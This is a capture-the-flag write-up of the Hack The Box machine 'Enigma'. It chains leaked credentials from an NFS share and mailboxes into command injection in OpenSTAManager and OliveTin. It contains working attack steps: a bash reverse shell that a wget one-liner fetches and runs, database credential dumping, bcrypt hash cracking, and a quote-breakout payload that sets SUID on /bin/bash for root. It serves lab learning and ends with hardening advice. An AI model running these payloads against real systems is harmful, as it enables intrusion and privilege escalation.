# HTB: Enigma


**Target:** 10.129.239.191 (`enigma.htb`)
**OS:** Linux (Ubuntu)
**Web app:** OpenSTAManager 2.9.8
**Internal service:** OliveTin 3000.10.0
**Path:** NFS → Mail → RCE → Hash Crack → Root

Enigma looks quiet from the outside. There are only a few services running, and none of them look scary at first glance. But the box hides a classic "paper trail" chain:

1. A file share meant for new-employee onboarding leaks a password.
2. That password opens a mailbox.
3. The mailbox has another password for an admin panel.
4. The admin panel runs an old app with a known command injection bug.
5. Root on the box runs an internal automation tool, which has its own, newer command injection bug.

Chain all of that and you get a shell, then a user flag, then root.

This write-up explains every step in plain English, the way I'd want it explained to me.

> **Think of it like this:** each service we break into doesn't hand us the keys to the whole castle. It hands us one clue — a password, a filename, a version number — that opens the next door.

---

## Table of Contents

- [Recon](#recon)
  - [Nmap scan](#nmap-scan)
  - [NFS: the leaked onboarding PDF](#nfs-the-leaked-onboarding-pdf)
  - [Mail: reading Kevin's and Sarah's inbox](#mail-reading-kevins-and-sarahs-inbox)
- [Foothold](#foothold)
  - [Meeting OpenSTAManager](#meeting-openstamanager)
  - [Finding CVE-2025-69212](#finding-cve-2025-69212)
  - [Exploiting it for a shell](#exploiting-it-for-a-shell)
  - [Stabilizing the shell](#stabilizing-the-shell)
- [User](#user)
  - [Credentials in config.inc.php](#credentials-in-configincphp)
  - [Cracking haris's hash & the user flag](#cracking-harishash-user-flag)
- [Root](#root)
  - [Finding OliveTin on port 1337](#finding-olivetin-on-port-1337)
  - [CVE-2026-27626 and the "Backup Database" button](#cve-2026-27626-and-the-backup-database-button)
  - [Root flag](#root-flag)
- [Summary & Lessons Learned](#summary--lessons-learned)
- [References](#references)

---

## Recon

### Nmap scan

Every box starts the same way: find out what's actually running before touching anything. I run a fast scan first to get a quick picture, then a full scan with version and script detection on every open port.

```bash
nmap -F 10.129.239.191
```

```
Host is up (0.36s latency).
Not shown: 92 closed tcp ports (reset)

PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
110/tcp  open  pop3
111/tcp  open  rpcbind
143/tcp  open  imap
993/tcp  open  imaps
995/tcp  open  pop3s
2049/tcp open  nfs
```

**What this means:** Eight open ports, and most of them are mail-related (`pop3`/`imap` and their encrypted "s" versions) or file-sharing related (`rpcbind`/`nfs`). That's unusual for a normal web server. It's a strong hint that credentials or files are going to leak from one of these services, not from the website itself.

Now the full scan:

```bash
nmap -p- -sCV -T4 --min-rate 10000 10.129.239.191
```

```
22/tcp   open  ssh       OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
80/tcp   open  http      nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://enigma.htb/
110/tcp  open  pop3      Dovecot pop3d
111/tcp  open  rpcbind   2-4
143/tcp  open  imap      Dovecot imapd (Ubuntu)
993/tcp  open  ssl/imap  Dovecot imapd (Ubuntu)
995/tcp  open  ssl/pop3  Dovecot pop3d
2049/tcp open  nfs_acl   3

rpcinfo shows mountd + nlockmgr + status -> NFS exports exist
```

**What this means:** Port 80 redirects to a hostname, `enigma.htb`, which means the server checks the `Host:` header. So I need to add that hostname to my local `/etc/hosts` before the site will load properly. Dovecot is the mail server software, and the `rpcinfo` output confirms NFS shares actually exist and are worth listing.

### NFS: the leaked onboarding PDF

Since NFS was open, the next step is to ask the server which folders it's willing to share. No login is needed for that.

```bash
echo "10.129.239.191 enigma.htb" | sudo tee -a /etc/hosts

showmount -e 10.129.239.191
```

```
Export list for 10.129.239.191:
/srv/nfs/onboarding *
```

**What this means:** The `*` next to the export means literally anyone is allowed to mount that folder — no username or password required. There was only one file in it, so it was clearly left there on purpose (or by mistake) for someone to find.

```bash
sudo mount -t nfs 10.129.239.191:/srv/nfs/onboarding /mnt/nfs_share
ls -la /mnt/nfs_share
```

```
-rw-r--r-- 1 root root 1751 Feb 19  2026 New_Employee_Access.pdf
```

```bash
cp New_Employee_Access.pdf /tmp/doc.pdf
pdftotext /tmp/doc.pdf -
```

The PDF turned out to be an internal "new employee system access" notice — exactly the kind of document an IT department sends to a new hire, except this one leaked onto a public NFS share:

```
Enigma Corp — IT Department: New Employee System Access

Employee: Kevin Mitchell
Department: Operations
Webmail URL: http://mail001.enigma.htb
Username: kevin
Password: Enigma2024!

"Please change your password upon first login."
```

**Credential found:** `kevin : Enigma2024!`

### Mail: reading Kevin's and Sarah's inbox

Dovecot is running IMAP/IMAPS. The fastest way to check a login by hand is `openssl s_client` straight into the encrypted port, then talking raw IMAP.

```bash
openssl s_client -connect 10.129.239.191:993 -quiet
```

```
a login kevin "Enigma2024!"
a OK [...] Logged in
a select inbox
* 1 EXISTS
a fetch 1 (body[header] body[text])
...
From: sarah@enigma.htb
Subject: Welcome to Enigma Corp, Kevin!

Hi Kevin, ... I'm Sarah from the Accounts department ...
```

**What this means:** Kevin's inbox itself was just a friendly onboarding email — no secrets in it — but it confirmed a second employee exists: `sarah@enigma.htb`. On boxes like this, password reuse between employees is a very common trick, so trying Kevin's exact password against Sarah's account costs nothing.

```bash
openssl s_client -connect 10.129.239.191:993 -quiet
```

```
a login sarah "Enigma2024!"
a OK [...] Logged in          <-- same password worked!
a select inbox
a fetch 1 (body[header] body[text])
...
From: it@enigma.htb
Subject: Re: OpenSTAManager Access Request

Hi Sarah,

Apologies for the delay. I have provisioned your access.

URL: http://support_001.enigma.htb
Username: admin
Password: Ne3s4rtars78s

Note: I will create a dedicated account for you shortly, for now
you can use the admin account to get started.
```

**Credential found (admin panel):** `admin : Ne3s4rtars78s` @ `http://support_001.enigma.htb`

**What this means:** Password reuse paid off again, and this time the reward is huge: full admin credentials for an internal web application. IT support even admits in plain text that they're handing out the shared admin account instead of creating Sarah her own account — a very realistic (and very bad) real-world habit.

---

## Foothold

### Meeting OpenSTAManager

Before logging into the admin panel, it's worth loading the plain company website on port 80 first, just to see what the business is about.

![enigma.htb: the public-facing Enigma Corp marketing site](images/01-enigma-corp-site.jpg)
*Figure 1 — enigma.htb, the public-facing "Enigma Corp" marketing site.*

The real target is the subdomain from the email: `support_001.enigma.htb`. After adding it to `/etc/hosts` the same way as before, logging in with `admin` / `Ne3s4rtars78s` drops straight into **OpenSTAManager** — an open-source helpdesk / invoicing platform used by IT shops.

![Logged in as admin on support_001.enigma.htb](images/02-openstamanager-dashboard.jpg)
*Figure 2 — Logged in as admin on support_001.enigma.htb.*

**What this means:** I now have full admin access to a real internal business application, not just a login page. That's already a foothold of sorts, but the goal is a shell on the server itself, so the next step is figuring out exactly which version of OpenSTAManager this is.

### Finding CVE-2025-69212

Every page of OpenSTAManager prints its version number in the footer. While poking around the admin panel, the version showed up clearly, so it was time to check it against known vulnerabilities.

![Version 2.9.8 confirmed in the footer](images/03-version-footer.jpg)
*Figure 3 — Version 2.9.8 confirmed in the footer, with public exploit research already open in the browser tabs.*

![A search confirms OpenSTAManager is affected by CVE-2025-69212](images/04-cve-search.jpg)
*Figure 4 — A quick search confirms OpenSTAManager ≤ 2.9.8 is affected by a critical OS command injection, CVE-2025-69212.*

**What this means:** CVE-2025-69212 is a **critical** OS command injection in how OpenSTAManager handles "P7M" files — a type of digitally signed invoice file. When the app unpacks a P7M attachment, it builds a system command using the attacker-controlled *filename* instead of its actual contents, and never checks that filename for dangerous characters like `;` or backticks. Give the uploaded file a filename that contains a shell command, and the server will run it.

| | |
|---|---|
| **CVE** | CVE-2025-69212 |
| **Affected** | OpenSTAManager ≤ 2.9.8 |
| **Root cause** | Unsanitized filename passed into `exec()` while decoding a signed invoice (`.p7m`) file |
| **Requirement** | Any authenticated user with access to the invoice-import feature |

### Exploiting it for a shell

Rather than hand-crafting the malicious ZIP from scratch, a public proof-of-concept script for this exact CVE was already on GitHub, so I pointed it at the target with the admin credentials in hand:

```bash
python3 exploit.py -t http://support_001.enigma.htb \
  -u admin -p Ne3s4rtars78s --webshell --rce
```

```
[*] Authenticating as admin...
[+] Authenticated successfully.

== PLUGIN DETECTION ==
[+] Found 2 candidate(s).
  |- Module ID: 14
  |- Plugin ID: 21
  `- Upload endpoint: save -> http://support_001.enigma.htb/actions.php

== WEBSHELL DEPLOYMENT ==
[*] Deploying: shell.php
[-] Upload failed.

== INTERACTIVE SHELL ==
[*] Switched to working module: 15/19
www-data@target:/var/www/html/openstamanager$ ls
CHANGELOG.md  FUNDING.yml  KNOWN-ISSUES.md  LICENSE ...
```

**What this means:** The script's own webshell upload failed, but it still found a working path to run commands directly (module 15/19), proving the command injection itself is real — the output of `ls` is literally the source code folder of OpenSTAManager on the server. That "shell" was usable but clunky (no proper terminal, easy to lose), so the next move was upgrading to a real reverse shell instead of fighting with the PoC's built-in one.

```bash
cat <<'EOF' > shell.sh
#!/bin/bash
bash -i >& /dev/tcp/10.10.15.88/4444 0>&1
EOF

chmod +x shell.sh
python3 -m http.server 800
```

On the target (through the injection "shell"):

```bash
wget -q http://10.10.15.88:800/shell.sh -O /tmp/shell.sh && bash /tmp/shell.sh
```

Back on my own machine:

```bash
nc -lvnp 4444
```

```
connect to [10.10.15.88] from (UNKNOWN) [10.129.239.191] 40088
www-data@enigma:~/html/openstamanager$
```

**What this means:** This is a standard two-step reverse shell trick: host a tiny script on my own machine with Python's built-in web server, then make the victim download and run it with `wget`. The script opens a connection straight back to my listening `nc` (netcat), which is far more stable than the exploit script's own channel.

### Stabilizing the shell

A raw netcat shell is missing a lot of normal terminal features (no job control, no clean Ctrl+C handling), which becomes a problem the moment I need to run something like `su` that asks for a password. The standard fix:

```bash
python3 -c 'import pty; pty.spawn("/bin/sh")'
```

Then background it with `Ctrl+Z`, and on my own machine:

```bash
stty raw -echo; fg
```

**What this means:** `pty.spawn` upgrades the connection to a real pseudo-terminal, and `stty raw -echo; fg` tells my own terminal to stop interfering and hand control fully to the remote shell. After this, arrow keys, Ctrl+C, and password prompts (like `su`) all work normally.

---

## User

### Credentials in config.inc.php

Any PHP app needs a database, and its credentials have to live somewhere on disk. OpenSTAManager keeps them in a predictable config file:

```bash
cat config.inc.php
```

```php
$db_host = 'localhost';
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
$db_name = 'openstamanager';
```

**What this means:** `www-data` (the web server user) has to be able to read this file for the app to work at all, which also means anyone who gets a shell as `www-data` can read it too. Database credentials like these are extremely valuable: even if they don't unlock a Linux login directly, the database itself usually holds every application user's password hash.

### Cracking haris's hash & the user flag

Using those database credentials, I dump the application's user table straight from MySQL:

```bash
mysql -u brollin -p'Fri3nds@9099' openstamanager -e "show tables;" | grep -i user
```

```
zz_check_user
zz_user_sedi
zz_users
```

```bash
mysql -u brollin -p'Fri3nds@9099' openstamanager -e "select username,password from zz_users;"
```

```
+----------+--------------------------------------------------------------+
| username | password                                                     |
+----------+--------------------------------------------------------------+
| admin    | $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu |
| haris    | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC |
+----------+--------------------------------------------------------------+
```

**What this means:** `haris` is a name I hadn't seen anywhere yet, but `/home` almost certainly has a matching Linux user. The `$2y$` prefix means these are bcrypt hashes: unlike a plain MD5 hash, bcrypt is deliberately slow to compute, which makes cracking it a lot more time-consuming, but far from impossible with a good wordlist.

```bash
echo '$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC' > haris_hash.txt
hashcat -m 3200 -a 0 haris_hash.txt /usr/share/wordlists/rockyou.txt
```

```
Hash.Mode........: 3200 (bcrypt $2*$, Blowfish (Unix))
Speed.#01........: 67 H/s
...
$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC:bestfriends
```

**Cracked password:** `haris : bestfriends`

```bash
su haris
```

```
Password: bestfriends
haris@enigma:~$ cat user.txt
0896894ac1188b5ae199c96f7c0ea57f
```

**User flag:** `0896894ac1188b5ae199c96f7c0ea57f`

---

## Root

### Finding OliveTin on port 1337

With a proper shell as `haris`, the usual privilege-escalation checklist applies: look for SUID binaries, sudo rights, cron jobs, and anything listening only on localhost (these are often internal tools not meant to be reached from outside — but very reachable now that I'm logged in locally).

```bash
ss -tlp
```

```
LISTEN  0  4096  127.0.0.1:1337  0.0.0.0:*
```

```bash
curl -i http://127.0.0.1:1337
```

```
HTTP/1.1 200 OK
<title>OliveTin</title>
<meta name="description" content="Give safe and simple access to
predefined shell commands from a web interface." />
```

```bash
ps aux | grep -i olivetin
```

```
root  1485  ... /usr/local/bin/OliveTin
```

```bash
OliveTin -version
```

```
version="3000.10.0"
```

**What this means:** Jackpot. OliveTin only listens on `127.0.0.1` (localhost), which is exactly why it never showed up in the original nmap scan from outside the box. More importantly, `ps aux` shows it's running as root, so any command I can trick it into running will also run as root.

### CVE-2026-27626 and the "Backup Database" button

OliveTin's whole job is to let a web user click a button and run a pre-defined shell command, things like "ping a host" or "check disk space." Version 3000.10.0 matches a critical, recently disclosed CVE (CVE-2026-27626): the safety filter that's supposed to block dangerous characters in user-supplied arguments has a gap for one specific argument type, intended for passwords. Any action that accepts a "password" style argument lets shell metacharacters straight through unfiltered.

The config file on this box (world-readable, as `haris`) defines an action called **Backup Database** that happens to take exactly that kind of argument for the database password:

```yaml
- title: Backup Database
  id: backup_database
  shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
  arguments:
    - name: db_user
      type: ascii_identifier   # restricted to safe characters
    - name: db_pass
      type: password            # <-- the gap in the filter
```

**What this means:** `db_user` is locked down to alphanumeric characters, so it's safe. But `db_pass`, sitting inside its own single quotes in the shell template, can contain anything, including a closing quote followed by a semicolon and a brand new command. That's the whole bug in one line.

| | |
|---|---|
| **CVE** | CVE-2026-27626 |
| **Affected** | OliveTin ≤ 3000.10.0 (fixed in 3000.10.1) |
| **Root cause** | The `password` argument type is excluded from OliveTin's shell-metacharacter filter |
| **Impact here** | Any shell-mode action using a `password` argument → command execution as the OliveTin process owner (root) |

### Root flag

OliveTin's web UI talks to its own backend over a simple REST API. The method the UI itself uses to launch a button is `POST /api/StartAction`. It took three attempts to get this working, and each one taught something useful.

**Attempt 1 — wrong JSON key**

```bash
curl -s -X POST http://127.0.0.1:1337/api/StartAction \
  -d '{"actionId": "backup_database", "arguments": [...]}'
```

```json
{"code":"not_found","message":"action with ID not found"}
```

**What this means:** Older write-ups for this API use the field name `actionId`, but this version of OliveTin renamed it to `bindingId`. Switching the key name fixed it instantly and returned a tracking ID, proof the action really did start running.

**Attempt 2 — right key, but the payload didn't fire**

```bash
curl -s -X POST http://127.0.0.1:1337/api/StartAction \
  -d '{"bindingId": "backup_database", "arguments": [
      {"name": "db_user", "value": "backup_svc"},
      {"name": "db_pass", "value": "x$(chmod +s /bin/bash)x"},
      {"name": "db_name", "value": "openstamanager"}]}'
```

```json
{"executionTrackingId":"0094db46-..."}
```

```bash
ls -la /bin/bash
```

```
-rwxr-xr-x 1 root root 1446024 /bin/bash     <-- no SUID bit! didn't work
```

**What this means:** The action ran successfully, but `$(...)` never actually executed. That's because the payload lands inside existing single quotes in the shell template (`-p'{{ db_pass }}'`). Inside single quotes, a shell treats everything as literal text, including command substitution. The fix is to break out of those quotes first.

**Attempt 3 — breaking out of the quotes**

```bash
cat > /tmp/payload.json <<'EOF'
{"bindingId": "backup_database", "arguments": [
  {"name": "db_user", "value": "backup_svc"},
  {"name": "db_pass", "value": "x'; chmod +s /bin/bash; echo '"},
  {"name": "db_name", "value": "openstamanager"}
]}
EOF

curl -s -X POST http://127.0.0.1:1337/api/StartAction \
  -H "Content-Type: application/json" -d @/tmp/payload.json
```

```json
{"executionTrackingId":"90beb6c9-..."}
```

```bash
ls -la /bin/bash
```

```
-rwsr-sr-x 1 root root 1446024 /bin/bash     <-- SUID bit is set!
```

```bash
bash -p
id
```

```
uid=1000(haris) gid=1000(haris) euid=0(root) egid=0(root) groups=0(root),...
```

```bash
cat /root/root.txt
```

```
b4330475e8a379d51393940c0c2b1ee2
```

**What this means:** Once templated by OliveTin, that payload turns into three separate shell statements joined by semicolons. The middle one, `chmod +s /bin/bash`, runs clean and outside any quoting, as root. Setting the SUID bit on `/bin/bash` means anyone who runs it afterwards with `bash -p` gets root's effective permissions, so the box is fully owned without ever needing a second reverse shell.

**Root flag:** `b4330475e8a379d51393940c0c2b1ee2`

---

## Summary & Lessons Learned

### Full attack chain

1. Anonymous NFS share leaks Kevin's webmail password.
2. Kevin's password is reused by Sarah — her inbox leaks the OpenSTAManager admin password.
3. OpenSTAManager 2.9.8 is vulnerable to **CVE-2025-69212** (P7M command injection) → shell as `www-data`.
4. `config.inc.php` leaks DB creds → `zz_users` table dumped → haris's bcrypt hash cracked with rockyou.
5. `su haris` → user flag.
6. OliveTin (root, `localhost:1337`) is vulnerable to **CVE-2026-27626** via its `password`-type argument → SUID `/bin/bash` → root flag.

### Lessons & hardening notes

- Never expose NFS exports with a wildcard (`*`) — restrict them to specific hosts.
- Don't email plaintext passwords, even internally, and never reuse the same password across multiple employee accounts.
- Keep self-hosted apps patched — CVE-2025-69212 was already fixed upstream by the time this box was built.
- Avoid sharing one admin account between staff members — it destroys any audit trail and multiplies blast radius.
- Don't store database passwords in plaintext config files readable by the web server user, and rotate them if the app is ever compromised.
- Internal admin tools like OliveTin should never run as root unless strictly necessary, and should stay patched just like internet-facing software — "it's only on localhost" is not a security boundary once an attacker has any shell at all.

---

## References

- CVE-2025-69212 — OpenSTAManager OS Command Injection (P7M processing)
- CVE-2026-27626 — OliveTin OS Command Injection via the `password` argument type
- OliveTin official docs — API method `StartAction`
